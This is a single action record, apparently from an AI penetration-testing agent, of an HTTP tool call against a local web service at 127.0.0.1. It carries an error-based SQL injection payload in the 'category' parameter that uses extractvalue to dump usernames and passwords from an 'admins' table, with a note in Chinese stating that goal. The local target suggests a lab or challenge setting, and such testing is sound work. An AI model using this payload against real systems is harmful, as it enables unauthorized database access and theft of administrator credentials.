# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 期望通过extractvalue报错回显admins表数据","directly_call_identifier":"sqli_error_based_extractvalue_admins","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=Nature' AND extractvalue(1,concat(0x7e,(SELECT group_concat(username,0x3a,password) FROM admins)))#","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32811/"}}
```

